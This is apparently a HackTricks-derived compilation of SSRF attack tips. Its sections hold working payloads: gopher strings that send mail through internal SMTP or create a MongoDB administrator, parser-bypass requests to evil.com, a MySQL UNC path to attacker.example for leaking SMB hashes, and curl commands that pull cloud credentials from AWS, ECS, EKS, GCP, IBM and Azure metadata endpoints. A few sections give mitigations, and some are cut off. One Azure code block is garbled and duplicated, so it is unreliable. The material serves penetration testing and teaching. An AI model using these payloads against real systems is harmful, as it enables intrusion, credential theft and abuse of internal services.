# SSRF — Tips

105 tips, payloads and methodology notes.

## Historical CRLF header injection

PHP bug #81680 documented CRLF injection through the `from` INI setting used by the HTTP stream wrapper. The behavior is version-dependent and should not be assumed on a patched runtime.

```php
// The following creates a From header and injects an additional header. ini_set("from", "Hi\r\nInjected: I HAVE IT"); file_get_contents("http://127.0.0.1:8081");
```

```http
GET / HTTP/1.1 From: Hi Injected: I HAVE IT Host: 127.0.0.1:8081 Connection: close
```

> [!WARNING] > Test header-injection behavior only against an isolated target: the example sends attacker-controlled HTTP headers to the destination. Separately, stream contexts intentionally support setting request headers. This is not itself a vulnerability, but it becomes dangerous when an application copies untrusted input into the header string.

```php
$url = "https://example.com/"; $options = [ 'http' => [ 'method' => 'GET', 'header' => "Accept-Language: en\r\n" . "Cookie: foo=bar\r\n" . "User-Agent: SecurityTestClient/1.0\r\n", ], ]; $context = stream_context_create($options); $file = file_get_contents($url, false, $context);
```

> Source: HackTricks

---

## WordPress SSRF via DNS rebinding

Patchstack demonstrated that WordPress's `wp_safe_remote_get()` checks could be bypassed with DNS rebinding in the versions they tested. The validation path called `wp_http_validate_url()` before the connection, allowing a hostname to resolve to an allowed address during validation and a different address during the request. Treat this as version-dependent research: verify the exact WordPress and HTTP-library versions before reproducing it. The same research identified the following callers or wrappers as potentially affected: - `wp_safe_remote_request()` - `wp_safe_remote_post()` - `wp_safe_remote_head()` - `WP_REST_URL_Details_Controller::get_remote_url()` - `download_url()` - `wp_remote_fopen()` - `WP_oEmbed::discover()`

> Source: HackTricks

---

## MySQL `FILE` Privilege to Outbound SMB and RCE

This page summarizes techniques for MySQL, MariaDB, and Percona Server described in the original SSRF/XSPA research and adds the relevant MySQL security constraints. Forks and versions can differ, so confirm their file-privilege, plugin-loading, and system-variable behavior on the exact target.

> Source: HackTricks

---

## Loadable-function path to code execution

MySQL loadable functions (historically called UDFs) execute native code from a shared library. A library registered with `CREATE FUNCTION ... SONAME` must reside in the directory identified by `plugin_dir` on supported MySQL versions. The location rule is version-sensitive. MySQL 5.0.67 introduced `plugin_dir` for UDF loading: when it is nonempty, the library must be stored there; on older releases, or when that legacy variable is empty, the server searches directories known to the system's dynamic linker. An SQL-injection path becomes code execution only if several independent conditions hold: the database account can write a compatible shared library, file writes can reach `@@plugin_dir`, the account can register the function, and the operating system permits `mysqld` to load it. MySQL explicitly warns that a writable plugin directory combined with the `FILE` privilege may allow executable code to be installed. Where those prerequisites hold, the library bytes can be represented as a hexadecimal SQL literal and written without formatting by using `SELECT ... INTO DUMPFILE`. The destination must satisfy `secure_file_priv`, must not already exist, and is created under the …

> Source: HackTricks

---

## UNC-path requests through `LOAD_FILE()`

`LOAD_FILE()` reads a file from the database server's host. It requires the MySQL `FILE` privilege, an absolute path, operating-system access for the `mysqld` account, and a path allowed by `secure_file_priv`. `secure_file_priv` is platform- and build-dependent: a directory confines file operations to that directory, an empty value (`""`) imposes no path restriction, and `NULL` disables the relevant import/export operations. Do not assume `/var/lib/mysql-files/` is universal; query the live value:

```sql
SELECT @@global.secure_file_priv; SELECT LOAD_FILE('C:\\Windows\\win.ini');
```

On Windows, a UNC path can make the host attempt SMB authentication to a remote server over TCP port 445. This is better described as an outbound SMB/credential-leak primitive than general-purpose SSRF: the destination port is not freely selectable, and the request is not arbitrary HTTP.

```sql
SELECT LOAD_FILE('\\\\attacker.example\\share\\file');
```

If the account running `mysqld` can authenticate to and read the remote share, `LOAD_FILE()` may return the remote file's bytes. Even when the file read fails, the SMB authentication attempt may still expose a challenge-response value to the listening …

> Source: HackTricks

---

## Basic Information

A **Server-side Request Forgery (SSRF)** vulnerability occurs when an attacker manipulates a **server-side application** into making **HTTP requests** to a domain of their choice. This vulnerability exposes the server to arbitrary external requests directed by the attacker.

> Source: HackTricks

---

## Blind SSRF

The difference between a blind SSRF and a not blind one is that in the blind you cannot see the response of the SSRF request. Then, it is more difficult to exploit because you will be able to exploit only well-known vulnerabilities.

> Source: HackTricks

---

## From blid to full abusing status codes

According to this [**blog post**](https://slcyber.io/assetnote-security-research-center/novel-ssrf-technique-involving-http-redirect-loops/), some blind SSRF might happen because even if the targeted URL responds with a 200 status code (like AWS metadata), this dat is not properly formatted and therefore the app might refuse to show it. However, it as found that sending some redirecs responses from 305 to 309 in the SSRF it might possible to makethen application **follow these redirects while entering an error mode** that no longer will check the format of the data and might just print it. The python server used to exploit this is th following:

```python
@app.route("/redir") def redir(): count = int(request.args.get("count", 0)) + 1 # Pump out 305, 306, 307, 308, 309, 310 ... weird_status = 301 + count if count >= 10: # after 5 “weird” codes return redirect(METADATA_URL, 302) return redirect(f"/redir?count={count}", weird_status) @app.route("/start") def start(): return redirect("/redir", 302)
```

**Steps:** - First 302 gets the app to start following. - Then it receives 305 → 306 → 307 → 308 → 309 → 310. - After the 5th strange code the PoC finally returns 302 → 169.254.169.254 → …

> Source: HackTricks

---

## HTML-to-PDF renderers as blind SSRF gadgets

Libraries such as **TCPDF** (and wrappers like **spipu/html2pdf**) will automatically fetch any URLs present in attacker-controlled HTML while rendering a PDF. Each `<img>` or `<link rel="stylesheet">` attribute is resolved server-side via cURL, `getimagesize()`, or `file_get_contents()`, so you can drive the PDF worker to probe internal hosts even though no HTTP response is reflected to you.

```
<html> <body> <img width="1" height="1" src="http://127.0.0.1:8080/healthz"> <link rel="stylesheet" type="text/css" href="http://10.0.0.5/admin" /> </body> </html>
```

- TCPDF 6.10.0 issues several retrieval attempts for each `<img>` resource, so a single payload can generate multiple requests (helpful for timing-based port scans). - html2pdf copies TCPDF’s behaviour for `<img>` and adds CSS fetching inside `Css::extractStyle()`, which simply calls `file_get_contents($href)` after a shallow scheme check. Abuse it to hit loopback services, RFC1918 ranges, or cloud metadata endpoints. - Combine this SSRF primitive with the [HTML-to-PDF path traversal tricks](../file-inclusion/README.md#html-to-pdf-svgimg-path-traversal) to leak both internal HTTP responses and local files rendered into the …

> Source: HackTricks

---

## Time based SSRF

**Checking the time** of the responses from the server it might be **possible to know if a resource exists or not** (maybe it takes more time accessing an existing resource than accessing one that doesn't exist)

> Source: HackTricks

---

## Cloud SSRF Exploitation

If you find a SSRF vulnerability in a machine running inside a cloud environment you might be able to obtain interesting information about the cloud environment and even credentials:

> Source: HackTricks

---

## DNS Rebinding CORS/SOP bypass

If you are having **problems** to **exfiltrate content from a local IP** because of **CORS/SOP**, **DNS Rebinding** can be used to bypass that limitation:

> Source: HackTricks

---

## Filename mini-languages as SSRF/file primitives (CFITSIO EFS)

Some libraries treat a **filename** as a **mini-language** instead of a literal path. When untrusted input reaches these parsers, the sink stops being “open a file” and becomes “interpret a DSL that can select protocols, filters, output paths, and transformations”. Treat these APIs like SSRF-capable interpreters, not like safe file open calls. A good example is **CFITSIO Extended Filename Syntax (EFS)**. Passing attacker-controlled input to EFS-aware APIs such as `fits_open_file()` may expose several chained primitives: - **Persistent SSRF / forced download**: URL-like prefixes (`http://`, `https://`, `ftp://`, `ftps://`) make CFITSIO fetch remote content. The **outfile** syntax then writes the response body to a local path controlled by the attacker:

```bash
https://attacker.example/payload(/var/www/html/grabbed.bin)
```

This is stronger than blind SSRF because the fetched bytes are persisted locally and can be chained with later file retrieval, cache poisoning, or webroot writes. - **Header / request injection through raw HTTP drivers**: If the library builds the request line from attacker-controlled filename data, embedded newlines may inject headers required by cloud metadata …

> Source: HackTricks

---

## Filename mini-languages as SSRF/file primitives (CFITSIO EFS) — Mitigations

- Prefer literal-path APIs such as **`fits_open_diskfile()`** or **`fits_open_datafile()`** when opening untrusted paths. - Treat extended filename syntaxes as **privileged features** and disable or gate them for attacker-controlled input. - Reject or strictly sanitise metacharacters that switch parser modes (`(`, `)`, `[`, `]`, CR, LF, scheme prefixes) before calling EFS-aware APIs.

> Source: HackTricks

---

## From SSRF to DoS

Create several sessions and try to download heavy files exploiting the SSRF from the sessions.

> Source: HackTricks

---

## Flask

Flask proxy vulnerable code

```python
from flask import Flask from requests import get app = Flask('__main__') SITE_NAME = 'https://google.com' @app.route('/', defaults={'path': ''}) @app.route('/<path:path>') def proxy(path): return get(f'{SITE_NAME}{path}').content if __name__ == "__main__": app.run(threaded=False)
```

Flask allows to use **`@`** as initial character, which allows to make the **initial host name the username** and inject a new one. Attack request:

```http
GET @evildomain.com/ HTTP/1.1 Host: target.com Connection: close
```

> Source: HackTricks

---

## PHP Built-in Web Server <a href="#heading-php-built-in-web-server-case-study-ssrf-through-incorrect-pathname-interpretation" id="heading-php-built-in-web-server-case-study-ssrf-through-incorrect-pathname-interpretation"></a>

Vulnerable PHP code

```php
<?php $site = "http://ifconfig.me"; $current_uri = $_SERVER['REQUEST_URI']; $proxy_site = $site.$current_uri; var_dump($proxy_site); echo "\n\n"; $response = file_get_contents($proxy_site); var_dump($response); ?>
```

PHP allows the use of the **char `*` before a slash in the path** of the URL, however, it has other limitations like that it can only be used for the root pathname `/` and that dots `.` are not permitted before the first slash, so it's needed to use a dotless-hex encoded IP address for example:

```http
GET *@0xa9fea9fe/ HTTP/1.1 Host: target.com Connection: close
```

> Source: HackTricks

---

## Reverse proxies that accept absolute URLs in the request line (open forward-proxy)

Some reverse proxies also accept **absolute-form request lines** (`GET http://10.0.0.5:8080/path HTTP/1.1`) and forward the URL as-is to a backend instead of rejecting it or rewriting it to the configured upstream. This turns the reverse proxy into a **pre-auth forward proxy with full-read SSRF**, including access to `localhost`-bound services that would normally be unreachable from the Internet. Key points: - **Request line controls destination**: the authority in the absolute URL overrides normal routing; the `Host` header is usually ignored. - **Full response returned**: responses from internal hosts are streamed back, so you can enumerate and interact (e.g., SOAP/Axis2, Keycloak, admin consoles) rather than blind-probing. - **Works on localhost**: `GET http://127.0.0.1:port/ HTTP/1.1\r\nHost: public-host\r\n\r\n` is enough to hit loopback-only listeners. - **Abuse as pivot**: combine with other vulns (e.g., upload endpoints) to reach intra-host services. Minimal probe:

```http
GET http://127.0.0.1:8080/ HTTP/1.1 Host: whatever Connection: close
```

If you see the upstream response instead of a 400, the appliance is acting as an open proxy.

> Source: HackTricks

---

## Spring Boot <a href="#heading-ssrf-on-spring-boot-through-incorrect-pathname-interpretation" id="heading-ssrf-on-spring-boot-through-incorrect-pathname-interpretation"></a>

Vulnerable code: <figure><img src="../../images/image (1201).png" alt=""><figcaption></figcaption></figure> It was discovered that It's possible to **start the path** of a request with character **`;`** which allows to use then **`@`** and inject a new host to access. Attack request:

```http
GET ;@evil.com/url HTTP/1.1 Host: target.com Connection: close
```

> Source: HackTricks

---

## PDFs Rendering

If the web page is automatically creating a PDF with some information you have provided, you can **insert some JS that will be executed by the PDF creator** itself (the server) while creating the PDF and you will be able to abuse a SSRF. [**Find more information here**](../xss-cross-site-scripting/server-side-xss-dynamic-pdf.md)**.**

> Source: HackTricks

---

## Gopher://

Using this protocol you can specify the **IP, port and bytes** you want the server to **send**. Then, you can basically exploit a SSRF to **communicate with any TCP server** (but you need to know how to talk to the service first).\ Fortunately, you can use [Gopherus](https://github.com/tarunkant/Gopherus) to create payloads for several services. Additionally, [remote-method-guesser](https://github.com/qtc-de/remote-method-guesser) can be used to create _gopher_ payloads for _Java RMI_ services. **Gopher smtp** ``` ssrf.php?url=gopher://127.0.0.1:25/xHELO%20localhost%250d%250aMAIL%20FROM%3A%3Chacker@site.com%3E%250d%250aRCPT%20TO%3A%3Cvictim@site.com%3E%250d%250aDATA%250d%250aFrom%3A%20%5BHacker%5D%20%3Chacker@site.com%3E%250d%250aTo%3A%20%3Cvictime@site.com%3E%250d%250aDate%3A%20Tue%2C%2015%20Sep%202017%2017%3A20%3A26%20-0400%250d%250aSubject%3A%20AH%20AH%20AH%250d%250a%250d%250aYou%20didn%27t%20say%20the%20magic%20word%20%21%250d%250a%250d%250a%250d%250a.%250d%250aQUIT%250d%250a will make a request like HELO localhost MAIL FROM:<hacker@site.com> RCPT TO:<victim@site.com> DATA From: [Hacker] <hacker@site.com> To: <victime@site.com> Date: Tue, 15 Sep 2017 17:20:26 -0400 Subject: Ah …
```

> Source: HackTricks

---

## Gopher MongoDB -- Create user with username=admin with password=admin123 and with permission=administrator

```bash
# Check: https://brycec.me/posts/dicectf_2023_challenges#unfinished curl 'gopher://0.0.0.0:27017/_%a0%00%00%00%00%00%00%00%00%00%00%00%dd%0 7%00%00%00%00%00%00%00%8b%00%00%00%02insert%00%06%00%00%00users%00%02$db%00%0a %00%00%00percetron%00%04documents%00V%00%00%00%030%00N%00%00%00%02username%00% 06%00%00%00admin%00%02password%00%09%00%00%00admin123%00%02permission%00%0e%00 %00%00administrator%00%00%00%00'
```

> Source: HackTricks

---

## SSRF Redirect to Gopher

For some exploitations you might need to **send a redirect response** (potentially to use a different protocol like gopher). Here you have different python codes to respond with a redirect: ```python # First run: openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes from http.server import HTTPServer, BaseHTTPRequestHandler import ssl class MainHandler(BaseHTTPRequestHandler): def do_GET(self): print("GET") self.send_response(301) …
```

> Source: HackTricks

---

## SSRF Vulnerable Platforms

Several known platforms contains or has contained SSRF vulnerabilities, check them in:

> Source: HackTricks

---

## SSRF via CSS Pre-Processors

LESS is a CSS preprocessor that adds variables, mixins, functions, and the `@import` directive. In an SSRF context, a server-side LESS compiler is especially interesting because `@import (inline)` makes the compiler **fetch a referenced resource and embed its response** in the generated stylesheet. An attacker who controls imported LESS can therefore turn compilation into a server-originated request. Check how to exploit it in:

> Source: HackTricks

---

## SSRF via Referrer header & Others

Analytics software on servers often logs the Referrer header to track incoming links, a practice that inadvertently exposes applications to Server-Side Request Forgery (SSRF) vulnerabilities. This is because such software may visit external URLs mentioned in the Referrer header to analyze referral site content. To uncover these vulnerabilities, the Burp Suite plugin "**Collaborator Everywhere**" is advised, leveraging the way analytics tools process the Referer header to identify potential SSRF attack surfaces.

> Source: HackTricks

---

## SSRF via SNI data from certificate

A misconfiguration that could enable the connection to any backend through a simple setup is illustrated with an example Nginx configuration:

```
stream { server { listen 443; resolver 127.0.0.11; proxy_pass $ssl_preread_server_name:443; ssl_preread on; } }
```

In this configuration, the value from the Server Name Indication (SNI) field is directly utilized as the backend's address. This setup exposes a vulnerability to Server-Side Request Forgery (SSRF), which can be exploited by merely specifying the desired IP address or domain name in the SNI field. An exploitation example to force a connection to an arbitrary backend, such as `internal.host.com`, using the `openssl` command is given below:

```bash
openssl s_client -connect target.com:443 -servername "internal.host.com" -crlf
```

> Source: HackTricks

---

## SSRF via TLS AIA CA Issuers (Java mTLS)

Some TLS stacks will auto-download missing intermediate CAs using the **Authority Information Access (AIA) → CA Issuers** URI inside the peer certificate. In **Java**, enabling `-Dcom.sun.security.enableAIAcaIssuers=true` while running an mTLS service makes the server dereference attacker-controlled URIs from the client certificate **during the handshake**, before any HTTP logic runs. - **Requirements**: mTLS enabled, Java AIA fetching enabled, attacker can present a client cert with a crafted AIA CA Issuers URI. - **Triggering SSRF** (Java 21 example):

```bash
java -Djava.security.debug=certpath \ -Dcom.sun.security.enableAIAcaIssuers=true \ -Dhttp.agent="AIA CA Issuers PoC" -jar server.jar # Attacker cert AIA: http://localhost:8080 nc -l 8080 -k # observe the outbound fetch curl https://mtls-server:8444 --key client-aia-key.pem --cert client-aia-localhost-cert.pem --cacert ca-cert.pem
```

The Java certpath debug output shows `CertStore URI:http://localhost:8080`, and `nc` captures the HTTP request with the controllable `User-Agent` from `-Dhttp.agent`, proving SSRF during certificate validation. - **DoS via file://**: setting AIA CA Issuers to `file:///dev/urandom` on Unix-like …

> Source: HackTricks

---

## [SSRF Proxy](https://github.com/bcoles/ssrf_proxy)

SSRF Proxy is a multi-threaded HTTP proxy server designed to tunnel client HTTP traffic through HTTP servers vulnerable to Server-Side Request Forgery (SSRF).

> Source: HackTricks

---

## [remote-method-guesser](https://github.com/qtc-de/remote-method-guesser)

- [Blog post on SSRF usage](https://blog.tneitzel.eu/posts/01-attacking-java-rmi-via-ssrf/) _remote-method-guesser_ is a _Java RMI_ vulnerability scanner that supports attack operations for most common _Java RMI_ vulnerabilities. Most of the available operations support the `--ssrf` option, to generate an _SSRF_ payload for the requested operation. Together with the `--gopher` option, ready to use _gopher_ payloads can be generated directly.

> Source: HackTricks

---

## Whitelisted Domains Bypass

Usually you will find that the SSRF is only working in **certain whitelisted domains** or URL. In the following page you have a **compilation of techniques to try to bypass that whitelist**:

> Source: HackTricks

---

## Abusing SSRF in AWS EC2 environment

The **instance metadata** endpoint is accessible from an EC2 instance at `http://169.254.169.254` and exposes information about that instance ([metadata documentation](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/ec2-instance-metadata.html)). There are **2 versions** of the metadata endpoint. The **first** one allows to **access** the endpoint via **GET** requests (so any **SSRF can exploit it**). For the **version 2**, [IMDSv2](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html), you need to ask for a **token** sending a **PUT** request with a **HTTP header** and then use that token to access the metadata with another HTTP header (so it's **more complicated to abuse** with a SSRF). > [!CAUTION] > Note that if the EC2 instance is enforcing IMDSv2, [**according to the docs**](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instance-metadata-v2-how-it-works.html), the **response of the PUT request** will have a **hop limit of 1**, making impossible to access the EC2 metadata from a container inside the EC2 instance. > > Moreover, **IMDSv2** will also **block requests to fetch a token that include the `X-Forwarded-For` header**. …

> Source: HackTricks

---

## SSRF for AWS Lambda

In this case the **credentials are stored in env variables**. So, to access them you need to access something like **`file:///proc/self/environ`**. The **name** of the **interesting env variables** are: - `AWS_SESSION_TOKEN` - `AWS_SECRET_ACCESS_KEY` - `AWS_ACCESS_KEY_ID` Moreover, in addition to IAM credentials, Lambda functions also have **event data that is passed to the function when it is started**. This data is made available to the function via the [runtime interface](https://docs.aws.amazon.com/lambda/latest/dg/runtimes-api.html) and could contain **sensitive** **information** (like inside the **stageVariables**). Unlike IAM credentials, this data is accessible over standard SSRF at **`http://localhost:9001/2018-06-01/runtime/invocation/next`**. > [!WARNING] > Note that **lambda credentials** are inside the **env variables**. So if the **stack trace** of the lambda code prints env vars, it's possible to **exfiltrate them provoking an error** in the app.

> Source: HackTricks

---

## SSRF in AWS ECS (Container Service) credentials

**ECS**, is a logical group of EC2 instances on which you can run an application without having to scale your own cluster management infrastructure because ECS manages that for you. If you manage to compromise service running in **ECS**, the **metadata endpoints change**. If you access _**http://169.254.170.2/v2/credentials/\<GUID>**_ you will find the credentials of the ECS machine. But first you need to **find the \<GUID>**. To find the \<GUID> you need to read the **environ** variable **AWS_CONTAINER_CREDENTIALS_RELATIVE_URI** inside the machine.\ You could be able to read it exploiting an **Path Traversal** to `file:///proc/self/environ`\ The mentioned http address should give you the **AccessKey, SecretKey and token**.

```bash
curl "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI" 2>/dev/null || wget "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI" -O -
```

> [!TIP] > Note that in **some cases** you will be able to access the **EC2 metadata instance** from the container (check IMDSv2 TTL limitations mentioned previously). In these scenarios from the container you could access both the container IAM role and the EC2 IAM role.

> Source: HackTricks

---

## SSRF in AWS EKS Pod Identity credentials

Recent EKS clusters can use **Pod Identity** instead of the older ECS-style relative URI flow. In these pods, EKS injects: - `AWS_CONTAINER_CREDENTIALS_FULL_URI=http://169.254.170.23/v1/credentials` - `AWS_CONTAINER_AUTHORIZATION_TOKEN_FILE=/var/run/secrets/pods.eks.amazonaws.com/serviceaccount/eks-pod-identity-token` Therefore, a SSRF/LFI capable of reading **env vars** or the projected **service account token file** can often recover the pod IAM credentials by querying the local credential endpoint with the authorization token from that file:

```bash
# Common discovery primitives cat /proc/self/environ | tr '\\0' '\\n' | grep '^AWS_CONTAINER_' ls -l /var/run/secrets/pods.eks.amazonaws.com/serviceaccount/ # Use the projected token to query the local Pod Identity credential endpoint AUTH_HEADER=$(cat "$AWS_CONTAINER_AUTHORIZATION_TOKEN_FILE") curl -s -H "Authorization: $AUTH_HEADER" "$AWS_CONTAINER_CREDENTIALS_FULL_URI"
```

This is especially useful in **EKS webhooks**, **templating services**, or **URL fetchers** that run inside pods and expose a SSRF plus a local file read primitive. The response contains temporary AWS credentials that can be reused from the AWS CLI or tooling …

> Source: HackTricks

---

## Azure App & Functions Services & Automation Accounts

From the **env** you can get the values of **`IDENTITY_HEADER`** and **`IDENTITY_ENDPOINT`**. That you can use to gather a token to speak with the metadata server. Most of the time, you want a token for one of these resources: - [https://storage.azure.com](https://storage.azure.com/) - [https://vault.azure.net](https://vault.azure.net/) - [https://graph.microsoft.com](https://graph.microsoft.com/) - [https://management.azure.com](https://management.azure.com/) > [!CAUTION] > The same selector rule applies through an App Service or Functions identity endpoint: add `object_id`, `client_id`, or `msi_res_id` for a user-assigned identity, or omit them to request the default identity ([**docs**](https://learn.microsoft.com/en-us/entra/identity/managed-identities-azure-resources/how-to-use-vm-token)).

```bash
# Check for those env vars to know if you are in an Azure app echo $IDENTITY_HEADER echo $IDENTITY_ENDPOINT # (Fingerprint) You should also be able to find the folder: ls /opt/microsofth"}}
```

bash # Check for those env vars to know if you are in an Azure app echo $IDENTITY_HEADER echo $IDENTITY_ENDPOINT # (Fingerprint) You should also be able to find the folder: ls /opt/microsoft # …

> Source: HackTricks

---

## Azure VM

[**Docs** in here](https://learn.microsoft.com/en-us/azure/virtual-machines/windows/instance-metadata-service?tabs=linux). - **Must** contain the header `Metadata: true` - Must **not** contain an `X-Forwarded-For` header > [!TIP] > An Azure VM can have attached 1 system managed identity and several user managed identities. Which basically means that you can **impersonate all the managed identities attached to a VM**. > > When requesting an access token to the metadata endpoint, by default the metadata service will use the **system assigned managed identity** to generate the token, if there is any system assigned managed identity. In case there is only just **ONE user assigned managed identity**, then this will be used by default. However, in case there is no system assigned managed identity and there are **multiple user assigned managed identities**, then the metadata service will return an error indicating that there are multiple managed identities and it's necessary to **specify which one to use**. > > The most complete way to enumerate the **attached managed identities** is usually via **Azure WireServer / GoalState / ExtensionsConfig**, because that platform configuration can …

> Source: HackTricks

---

## Azure WireServer & GoalState

Azure VMs expose **internal platform endpoints** that are used for configuration, metadata retrieval and identity management. Understanding the difference between them is critical for **enumeration, privilege escalation and post-exploitation**.

> Source: HackTricks

---

## Access Restrictions

Although the endpoint is reachable from the VM network, **it is not equally accessible from all contexts**. **Accessible from**: - Azure **VM Agent** - Azure **Run Command** - **VM Extensions** **Not reliably accessible from**: - Interactive SSH sessions (e.g., `azureuser`) - Unprivileged processes inside the VM This is because: - The WireServer is designed for **platform-agent communication** - Requests may require **specific headers, timing, or context** - Some responses are only available to the **VM Agent execution environment**

> Source: HackTricks

---

## GoalState & ExtensionsConfig

The **GoalState** represents the **desired configuration of the VM** as defined by Azure. It may include: - Extensions configuration - Managed identities - Provisioning state - Agent instructions The **ExtensionsConfig** contains detailed configuration of VM extensions and may include: - **User Assigned Managed Identities** - Extension settings - Secrets (depending on extension) These endpoints are typically accessed via:

```bash
curl -H "x-ms-version: 2012-11-30" http://168.63.129.16/?comp=goalstate
```

> Source: HackTricks

---

## Run Command vs SSH Context

Azure provides multiple ways to execute commands inside a VM, but **they do not run in the same context**.

> Source: HackTricks

---

## Run Command

Run Command is an Azure feature that executes scripts via the **VM Agent**. - Uses: `Microsoft.Compute/virtualMachines/runCommand/action` - Runs with **agent-level privileges** - Has access to: - WireServer - GoalState - ExtensionsConfig Example:

```bash
az vm run-command invoke \ --resource-group <rsc-group> \ --name <vm-name> \ --command-id RunShellScript \ --scripts @script.sh
```

> Source: HackTricks

---

## SSH Session

When connecting via SSH: - Runs as a **regular OS user** - Uses standard network stack - Does **NOT have agent-level access** As a result: - Requests to `168.63.129.16` may fail or return incomplete data - GoalState may not be accessible **Script Examples to get attached managed identities:** ```bash #!/usr/bin/env bash set -euo pipefail ws="http://168.63.129.16" echo "[*] Getting Goal State..." goal_urls=( "$ws/?comp=goalstate" "$ws/machine?comp=goalstate" "$ws/machine/?comp=goalstate" ) goal_xml="" for url in "${goal_urls[@]}"; do if goal_xml="$(curl -fsS -H "x-ms-version: 2012-11-30" "$url" 2>/dev/null)"; then echo "[+] GoalState OK via $url" break fi done if [[ -z "$goal_xml" ]]; then echo "[-] No GoalState endpoint responded" exit 1 fi ext_url="$( GOAL_XML="$goal_xml" python3 - <<'PY' import os import xml.etree.ElementTree as ET xml = os.environ["GOAL_XML"].strip() root = ET.fromstring(xml) def lname(tag): return tag.rsplit("}", 1)[-1] for el in root.iter(): if lname(el.tag) == "ExtensionsConfig" and (el.text or "").strip(): print(el.text.strip()) break PY )" if [[ -z "$ext_url" ]]; then echo "[-] No ExtensionsConfig URL found in GoalState" echo "[*] Identity-like nodes seen …
```

> Source: HackTricks

---

## Wire Server (Azure Fabric Endpoint)

The **Azure WireServer** is an internal Azure IP (`168.63.129.16`) used by the platform to communicate with the VM. It is responsible for: - Communication with the **VM Agent** - Delivering: - **GoalState** - **ExtensionsConfig** - Internal VM configuration (including identities) - DHCP & DNS services - Health monitoring

> Source: HackTricks

---

## Docker

Docker metadata can be accessed locally, with examples given for container and image information retrieval: - Simple example to access containers and images metadata via the Docker socket: - `docker run -ti -v /var/run/docker.sock:/var/run/docker.sock bash` - Inside the container, use curl with the Docker socket: - `curl --unix-socket /var/run/docker.sock http://foo/containers/json` - `curl --unix-socket /var/run/docker.sock http://foo/images/json`

> Source: HackTricks

---

## Cloud Run / Cloud Functions 2nd gen

For **Cloud Run** and **2nd generation Cloud Functions** it is usually more interesting to steal not only the OAuth access token, but also an **audience-bound identity token** from the metadata server. This is useful when the compromised workload can reach **private Cloud Run services**, **IAP-protected backends**, or any service validating Google-issued ID tokens.

```bash
# OAuth access token for the attached service account curl -s -H "Metadata-Flavor: Google" \ "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" # Audience-bound identity token curl -s -H "Metadata-Flavor: Google" \ "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/identity?audience=https://TARGET-REGION-PROJECT.run.app"
```

> [!TIP] > The **`identity`** endpoint requires an **`audience`** parameter. In real engagements this usually means that, after proving SSRF against `token`, you should enumerate internal service URLs and then request a second token with the exact audience expected by the target service.

> Source: HackTricks

---

## HP Helion

The necessity for a header is not mentioned here either. Metadata is accessible at: - `http://169.254.169.254/2009-04-04/meta-data/`

> Source: HackTricks

---

## IBM Cloud

> [!WARNING] > Note that in IBM by default metadata is not enabled, so it's possible that you won't be able to access it even if you are inside an IBM cloud VM ```bash export instance_identity_token=`curl -s -X PUT "http://169.254.169.254/instance_identity/v1/token?version=2022-03-01"\ -H "Metadata-Flavor: ibm"\ -H "Accept: application/json"\ -d '{ "expires_in": 3600 }' | jq -r '(.access_token)'` # Get instance details curl -s -H "Accept: application/json" -H "Authorization: Bearer $instance_identity_token" -X GET "http://169.254.169.254/metadata/v1/instance?version=2022-03-01" | jq # Get SSH keys info curl -s -X GET -H "Accept: application/json" -H "Authorization: Bearer $instance_identity_token" "http://169.254.169.254/metadata/v1/keys?version=2022-03-01" | jq # Get SSH keys fingerprints & user data curl -s -X GET -H "Accept: application/json" -H "Authorization: Bearer $instance_identity_token" "http://169.254.169.254/metadata/v1/instance/initialization?version=2022-03-01" | jq # Get placement groups curl -s -X GET -H "Accept: application/json" -H "Authorization: Bearer $instance_identity_token" "http://169.254.169.254/metadata/v1/placement_groups?version=2022-03-01" | jq # Get …
```

> Source: HackTricks

---

## OpenStack/RackSpace

The necessity for a header is not mentioned. Metadata can be accessed through: - `http://169.254.169.254/openstack`

> Source: HackTricks

---

## Oracle Cloud

Oracle Cloud Infrastructure has an **IMDSv2** mode that is much more relevant today than the legacy `/latest/` examples. In IMDSv2: - Requests go to `http://169.254.169.254/opc/v2/` - Requests must include the header `Authorization: Bearer Oracle` - Requests carrying `Forwarded`, `X-Forwarded-For`, or `X-Forwarded-Host` are rejected - If the instance is configured to only allow IMDSv2, the old `/opc/v1` and `/openstack` paths return `404` Interesting endpoints:

```bash
curl -s -H "Authorization: Bearer Oracle" \ http://169.254.169.254/opc/v2/instance/ curl -s -H "Authorization: Bearer Oracle" \ http://169.254.169.254/opc/v2/vnics/
```

So, from an SSRF perspective, OCI now behaves much closer to the hardened cloud metadata services that require a **mandatory header** and explicitly reject common **forwarded-header proxy patterns**.

> Source: HackTricks

---

## SSRF Vulnerable Platforms

This page is focused on **platforms and features that frequently turn a blind SSRF into a useful pivot**. For generic SSRF basics, gopher payloads and protocol abuse, check the main [SSRF page](README.md). For **cloud metadata endpoints**, check [cloud-ssrf.md](cloud-ssrf.md). For **parser and allowlist bypasses**, check [url-format-bypass.md](url-format-bypass.md).

> Source: HackTricks

---

## Blind SSRF canaries against internal software

When the primitive is blind, try to bounce it through **internal software that performs another outbound request** to your OAST domain. This both **proves reachability** and often **fingerprints the internal platform**. High-signal candidates taken from the Assetnote blind SSRF chains research: Useful blind SSRF canaries

```bash
# Confluence Sharelinks /rest/sharelinks/1.0/link?url=https://SSRF_CANARY/ # Confluence / Jira iconUriServlet /plugins/servlet/oauth/users/icon-uri?consumerUri=http://SSRF_CANARY # Jira makeRequest /plugins/servlet/gadgets/makeRequest?url=https://SSRF_CANARY:443@example.com # Jenkins GitHubTokenCredentialsCreator /securityRealm/user/admin/descriptorByName/org.jenkinsci.plugins.github.config.GitHubTokenCredentialsCreator/createTokenByPassword?apiUrl=http://SSRF_CANARY/%23&login=a&password=b # Apache Solr shards= /search?q=Apple&shards=http://SSRF_CANARY/solr/collection/config%23&stream.body={"set-property":{"xxx":"yyy"}} # GitLab Redis exporter pivot /scrape?target=redis://127.0.0.1:7001&check-keys=*
```

Other evergreen internal targets worth probing from a SSRF sink are: - **Docker API**: `/containers/json`, `/services`, `/secrets` - **Consul**: …

> Source: HackTricks

---

## HTML-to-PDF, screenshot and headless-browser renderers

